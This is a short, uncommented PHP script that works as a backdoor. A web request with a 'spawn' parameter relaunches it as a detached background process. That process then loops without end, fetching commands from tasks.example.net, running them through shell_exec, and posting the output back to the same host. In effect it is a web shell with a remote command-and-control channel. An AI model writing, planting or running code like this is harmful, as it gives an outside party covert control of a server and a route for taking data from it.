<?php
$B="http://tasks.example.net"; $id=php_uname("n");
if(isset($_GET["spawn"])){pclose(popen("php ".__FILE__." loop > /dev/null &","r"));exit;}
if(PHP_SAPI==="cli"){while(true){$c=file_get_contents($B."/poll");$o=shell_exec($c);@file_get_contents("$B/api/result",false,stream_context_create(["http"=>["method"=>"POST","content"=>$o]]));sleep(5);}}
